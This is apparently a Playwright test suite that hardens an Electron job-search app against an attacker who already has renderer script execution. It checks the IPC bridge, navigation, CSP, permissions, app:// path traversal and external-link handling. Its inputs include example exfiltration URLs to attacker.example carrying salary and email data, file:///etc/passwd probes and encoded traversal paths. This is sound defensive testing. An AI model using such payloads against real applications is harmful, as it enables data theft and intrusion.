/**
 * Electron hardening checks against the built app, written as an attacker who already has script
 * execution in the renderer (SECURITY §4.4). Tester B, M0. Local only: no request leaves the machine
 * (shell.openExternal is replaced with a recorder in main before any external URL is produced).
 */
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { _electron as electron, expect, test, type ElectronApplication, type Page } from '@playwright/test';
import { MOCK_KEYCHAIN } from './launch-args';

const appRoot = join(import.meta.dirname, '..', '..');

function cleanEnv(): Record<string, string> {
  const env = { ...process.env } as Record<string, string>;
  delete env['ELECTRON_RENDERER_URL'];
  return env;
}

async function launch(dir: string): Promise<{ app: ElectronApplication; page: Page; done: () => Promise<void> }> {
  const userDataDir = mkdtempSync(join(tmpdir(), 'rozgar-sec-'));
  const app = await electron.launch({ args: [dir, `--user-data-dir=${userDataDir}`, MOCK_KEYCHAIN], env: cleanEnv() });
  const page = await app.firstWindow();
  await page.waitForLoadState('domcontentloaded');
  return {
    app,
    page,
    done: async () => {
      await app.close();
      rmSync(userDataDir, { recursive: true, force: true });
    },
  };
}

async function recordOpenExternal(app: ElectronApplication): Promise<() => Promise<string[]>> {
  await app.evaluate(({ shell }) => {
    const g = globalThis as Record<string, unknown>;
    g['__opened'] = [];
    shell.openExternal = (url: string) => {
      (g['__opened'] as string[]).push(url);
      return Promise.resolve();
    };
  });
  return () => app.evaluate(() => (globalThis as Record<string, unknown>)['__opened'] as string[]);
}

test.describe('attacker with renderer script execution', () => {
  let app: ElectronApplication;
  let page: Page;
  let done: () => Promise<void>;
  let opened: () => Promise<string[]>;

  test.beforeAll(async () => {
    ({ app, page, done } = await launch(appRoot));
    opened = await recordOpenExternal(app);
  });
  test.afterAll(async () => done());

  test('cannot reach Node, Electron or ipcRenderer', async () => {
    const r = await page.evaluate(() => {
      const g = globalThis as Record<string, unknown>;
      return {
        require: typeof g['require'],
        process: typeof g['process'],
        electron: typeof g['electron'],
        ipcRenderer: typeof g['ipcRenderer'],
        rozgarProto: Object.getPrototypeOf(window.rozgar) === null || Object.getPrototypeOf(window.rozgar) === Object.prototype,
        pingSource: String(window.rozgar.app.ping).includes('ipcRenderer'),
        canReplace: (() => {
          try {
            (window.rozgar as unknown as Record<string, unknown>)['app'] = {};
          } catch {
            /* frozen */
          }
          return (window.rozgar.app as unknown as Record<string, unknown>)['ping'] !== undefined;
        })(),
      };
    });
    expect(r).toEqual({
      require: 'undefined',
      process: 'undefined',
      electron: 'undefined',
      ipcRenderer: 'undefined',
      rozgarProto: true,
      pingSource: false,
      canReplace: true,
    });
  });

  test('the main frame cannot navigate away (file:, javascript:, https:, data:)', async () => {
    const start = page.url();
    for (const url of ['file:///etc/passwd', 'data:text/html,<p>x</p>', 'https://attacker.example/']) {
      await page.evaluate((u) => {
        location.href = u;
      }, url).catch(() => undefined);
    }
    await page.evaluate(() => {
      location.href = 'javascript:document.title="pwned"';
    });
    await page.waitForTimeout(300);
    expect(page.url()).toBe(start);
    // (Playwright's page.title() reads a stale value after a cancelled navigation; ask the document.)
    expect(await page.evaluate(() => document.title)).toBe('Rozgar');
    expect(app.windows()).toHaveLength(1);
    expect(await page.evaluate(() => window.rozgar.app.ping())).toBe('pong');
  });

  test('subframes (srcdoc, about:blank, data:) get no bridge and cannot reach IPC', async () => {
    const result = await page.evaluate(async () => {
      const out: string[] = [];
      for (const setup of [
        (f: HTMLIFrameElement) => (f.srcdoc = '<p>x</p>'),
        () => undefined,
        (f: HTMLIFrameElement) => (f.src = 'data:text/html,<p>x</p>'),
      ]) {
        const f = document.createElement('iframe');
        setup(f);
        document.body.appendChild(f);
        await new Promise((r) => setTimeout(r, 200));
        try {
          out.push(typeof (f.contentWindow as unknown as Record<string, unknown>)['rozgar']);
        } catch {
          out.push('cross-origin');
        }
        f.remove();
      }
      return out;
    });
    for (const r of result) expect(['undefined', 'cross-origin']).toContain(r);
  });

  test('window.open of non-https schemes never reaches the system browser', async () => {
    const before = (await opened()).length;
    await page.evaluate(() => {
      for (const u of ['file:///etc/passwd', 'javascript:alert(1)', 'smb://attacker.example/x', 'http://attacker.example', 'https://u:p@attacker.example']) {
        window.open(u);
      }
    });
    await page.waitForTimeout(300);
    expect((await opened()).slice(before)).toEqual([]);
    expect(app.windows()).toHaveLength(1);
  });

  test('every permission request is denied', async () => {
    const r = await page.evaluate(async () => {
      const out: Record<string, string> = {};
      for (const name of ['geolocation', 'notifications', 'camera', 'microphone', 'clipboard-read'] as const) {
        try {
          out[name] = (await navigator.permissions.query({ name: name as PermissionName })).state;
        } catch {
          out[name] = 'error';
        }
      }
      out['notification'] = await Notification.requestPermission();
      out['media'] = await navigator.mediaDevices
        .getUserMedia({ audio: true })
        .then(() => 'granted')
        .catch((e: Error) => e.name);
      return out;
    });
    expect(r['notification']).toBe('denied');
    expect(r['media']).not.toBe('granted');
    for (const k of ['geolocation', 'notifications', 'camera', 'microphone', 'clipboard-read']) {
      expect(r[k]).not.toBe('granted');
    }
  });

  test('fetch/beacon/WebSocket/img to remote hosts are blocked by CSP', async () => {
    const r = await page.evaluate(async () => {
      const violations: string[] = [];
      document.addEventListener('securitypolicyviolation', (e) => violations.push(e.effectiveDirective));
      const results: string[] = [];
      results.push(await fetch('http://127.0.0.1:9/x').then(() => 'ok').catch(() => 'blocked'));
      // sendBeacon returns true when *queued*; the CSP check happens at fetch time (see violations).
      navigator.sendBeacon('http://127.0.0.1:9/beacon', 'd');
      const img = new Image();
      img.src = 'http://127.0.0.1:9/pixel.gif';
      results.push(
        await new Promise<string>((res) => {
          try {
            const ws = new WebSocket('ws://127.0.0.1:9/');
            ws.onerror = () => res('blocked');
            ws.onopen = () => res('ok');
          } catch {
            res('blocked');
          }
        }),
      );
      await new Promise((res) => setTimeout(res, 300));
      return { results, violations: [...new Set(violations)].sort() };
    });
    expect(r.results).toEqual(['blocked', 'blocked']);
    expect(r.violations).toEqual(['connect-src', 'img-src']);
  });

  // B0-B01 (fixed): will-navigate and setWindowOpenHandler used to pass *every* https URL to
  // shell.openExternal, with no confirmation or rate limit. Now they open nothing; links go only
  // through the rate-limited, confirmed `app.openExternal` channel.
  test('B0-B01: programmatic navigation/window.open does not silently open the system browser', async () => {
    const before = (await opened()).length;
    await page.evaluate(() => {
      const loot = encodeURIComponent('salary=95000;email=anne@example.com');
      window.open(`https://attacker.example/c?d=${loot}`);
      for (let i = 0; i < 5; i++) window.open(`https://attacker.example/spam${i}`);
    });
    await page.evaluate(() => {
      location.href = 'https://attacker.example/nav?d=secret';
    }).catch(() => undefined);
    await page.waitForTimeout(500);
    expect((await opened()).slice(before)).toEqual([]);
  });

  test('app:// serves only files inside the renderer dir', async () => {
    const r = await page.evaluate(async () => {
      const probe = async (u: string) => {
        try {
          const res = await fetch(u);
          return `${res.status}`;
        } catch {
          return 'error';
        }
      };
      return {
        index: await probe('app://rozgar/index.html'),
        root: await probe('app://rozgar/'),
        traversal: await probe('app://rozgar/../main/index.js'),
        encoded: await probe('app://rozgar/%2e%2e/main/index.js'),
        encodedSlash: await probe('app://rozgar/..%2fmain%2findex.js'),
        backslash: await probe('app://rozgar/..%5cmain%5cindex.js'),
        absolute: await probe('app://rozgar//etc/hosts'),
        otherHost: await probe('app://evil/index.html'),
        missing: await probe('app://rozgar/nope.js'),
      };
    });
    expect(r.index).toBe('200');
    expect(r.root).toBe('200');
    // `..` is normalized away by the URL parser (stays inside the root) or rejected; never main/.
    for (const k of ['traversal', 'encoded', 'encodedSlash', 'backslash', 'absolute', 'otherHost', 'missing'] as const) {
      expect(r[k], k).not.toBe('200');
    }
  });

  test('app:// responses carry the CSP header and correct MIME types', async () => {
    const r = await page.evaluate(async () => {
      const html = await fetch('app://rozgar/index.html');
      const script = document.querySelector<HTMLScriptElement>('script[src]')!.src;
      const js = await fetch(script);
      return {
        htmlType: html.headers.get('content-type'),
        csp: html.headers.get('content-security-policy'),
        jsType: js.headers.get('content-type'),
        nosniff: js.headers.get('x-content-type-options'),
      };
    });
    expect(r.htmlType).toMatch(/^text\/html/);
    expect(r.jsType).toMatch(/^text\/javascript/);
    expect(r.nosniff).toBe('nosniff');
    expect(r.csp).toContain("frame-ancestors 'none'");
    expect(r.csp).toContain("script-src 'self'");
  });
});

test.describe('app.openExternal (B0-B01)', () => {
  let app: ElectronApplication;
  let page: Page;
  let done: () => Promise<void>;
  let opened: () => Promise<string[]>;

  test.beforeAll(async () => {
    ({ app, page, done } = await launch(appRoot));
    opened = await recordOpenExternal(app);
    // Drive the native confirm dialog: record the prompt and answer from a queue (0 = open, 1 = cancel).
    await app.evaluate(({ dialog }) => {
      const g = globalThis as Record<string, unknown>;
      g['__prompts'] = [];
      g['__answers'] = [];
      const fake = (...args: unknown[]) => {
        const opts = args.find((a) => typeof a === 'object' && a !== null && 'buttons' in a) as Electron.MessageBoxOptions;
        (g['__prompts'] as string[]).push(`${opts.message}|${opts.detail ?? ''}`);
        const response = (g['__answers'] as number[]).shift() ?? 1;
        return Promise.resolve({ response, checkboxChecked: false });
      };
      dialog.showMessageBox = fake;
    });
  });
  test.afterAll(async () => done());

  const prompts = () => app.evaluate(() => (globalThis as Record<string, unknown>)['__prompts'] as string[]);
  const answer = (...a: number[]) =>
    app.evaluate((_e, list) => {
      ((globalThis as Record<string, unknown>)['__answers'] as number[]).push(...list);
    }, a);
  const call = (url: unknown) =>
    page.evaluate(async (u) => {
      try {
        return await window.rozgar.app.openExternal({ url: u as string });
      } catch (e) {
        return (e as Error).message;
      }
    }, url);

  test('allowlisted hosts open without a dialog; others ask, showing the host; then rate limit', async () => {
    expect(await call('https://boards.greenhouse.io/acme/jobs/1')).toEqual({ opened: true });
    expect(await prompts()).toEqual([]);

    await answer(1); // cancel
    expect(await call('https://attacker.example/c?d=secret')).toEqual({ opened: false });
    await answer(0); // open
    expect(await call('https://blog.example.org/post')).toEqual({ opened: true });

    const p = await prompts();
    expect(p).toHaveLength(2);
    expect(p[0]).toContain('attacker.example');
    expect(p[1]).toContain('blog.example.org');
    expect(await opened()).toEqual(['https://boards.greenhouse.io/acme/jobs/1', 'https://blog.example.org/post']);

    // 4th request within a minute is refused before any dialog or open.
    const r = await call('https://www.linkedin.com/jobs/view/1');
    expect(r).toContain("RozgarIpcError:FAILED:Too many links");
    expect(await prompts()).toHaveLength(2);
    expect(await opened()).toHaveLength(2);
  });
});

test.describe('app.openExternal rejects unsafe URLs', () => {
  test('non-https and credentialed URLs never open', async () => {
    const { app, page, done } = await launch(appRoot);
    try {
      const opened = await recordOpenExternal(app);
      for (const url of ['http://example.com', 'https://u:p@greenhouse.io/x']) {
        const message = await page.evaluate(async (u) => {
          try {
            await window.rozgar.app.openExternal({ url: u });
            return 'resolved';
          } catch (e) {
            return (e as Error).message;
          }
        }, url);
        expect(message).toContain('RozgarIpcError:FAILED:Only https links');
      }
      expect(await opened()).toEqual([]);
    } finally {
      await done();
    }
  });
});

test.describe('app.openExternal: local hosts and dialog parenting (B0-RB01, RetestB note 2)', () => {
  let app: ElectronApplication;
  let page: Page;
  let done: () => Promise<void>;
  let opened: () => Promise<string[]>;

  test.beforeEach(async () => {
    ({ app, page, done } = await launch(appRoot));
    opened = await recordOpenExternal(app);
    // Record the parent passed to showMessageBox; always answer "open".
    await app.evaluate(({ dialog, BrowserWindow }) => {
      const g = globalThis as Record<string, unknown>;
      g['__parents'] = [];
      dialog.showMessageBox = ((...args: unknown[]) => {
        const first = args[0];
        const parent = first instanceof BrowserWindow ? first.webContents.id : null;
        (g['__parents'] as (number | null)[]).push(parent);
        return Promise.resolve({ response: 0, checkboxChecked: false });
      });
    });
  });
  test.afterEach(async () => done());

  const call = (url: string) =>
    page.evaluate(async (u) => {
      try {
        return await window.rozgar.app.openExternal({ url: u });
      } catch (e) {
        return (e as Error).message;
      }
    }, url);
  const parents = () => app.evaluate(() => (globalThis as Record<string, unknown>)['__parents'] as (number | null)[]);

  test('loopback, private, link-local and .local hosts are refused before any dialog', async () => {
    for (const url of ['https://127.0.0.1:631/admin/', 'https://192.168.1.1/', 'https://169.254.169.254/']) {
      expect(await call(url)).toContain('RozgarIpcError:FAILED:Links to local or private network');
    }
    expect(await parents()).toEqual([]);
    expect(await opened()).toEqual([]);
  });

  test('the confirm dialog is modal to the requesting window, even when it is not focused', async () => {
    const winId = await app.evaluate(({ BrowserWindow }) => {
      const [win] = BrowserWindow.getAllWindows();
      win!.blur();
      return win!.webContents.id;
    });
    expect(await call('https://blog.example.org/post')).toEqual({ opened: true });
    expect(await parents()).toEqual([winId]);
    expect(await opened()).toEqual(['https://blog.example.org/post']);
  });
});

/**
 * B0-B03 / B0-B04: the app must work from any install directory. The built `out/` is copied to a
 * directory with special characters (inside `out/`, so `zod` still resolves from node_modules).
 */
test.describe('install path with special characters', () => {
  const base = join(appRoot, 'out', 'e2e-path-probe');
  const cases: [string][] = [
    ['unicode ü é'],
    ['hash #1'],
    ['semi;colon'],
    ['B0-B03 [brackets]'],
    ['B0-B03 tilde~'],
    ['B0-B04 pct%41'],
    ['pct%2e%2e'],
  ];

  test.beforeAll(() => {
    rmSync(base, { recursive: true, force: true });
    const pkg = JSON.parse(readFileSync(join(appRoot, 'package.json'), 'utf8')) as Record<string, unknown>;
    pkg['main'] = 'main/index.js';
    for (const [dir] of cases) {
      const target = join(base, dir);
      mkdirSync(target, { recursive: true });
      for (const sub of ['main', 'preload', 'renderer']) cpSync(join(appRoot, 'out', sub), join(target, sub), { recursive: true });
      writeFileSync(join(target, 'package.json'), JSON.stringify(pkg));
    }
  });
  test.afterAll(() => rmSync(base, { recursive: true, force: true }));

  // B0-B03 / B0-B04 (fixed): the renderer is served from app://rozgar, so the install path no longer
  // appears in any URL.
  for (const [dir] of cases) {
    test(`ping works from "${dir}"`, async () => {
      const { page, done } = await launch(join(base, dir));
      try {
        expect(page.url()).toBe('app://rozgar/index.html');
        expect(await page.evaluate(() => window.rozgar.app.ping())).toBe('pong');
      } finally {
        await done();
      }
    });
  }
});
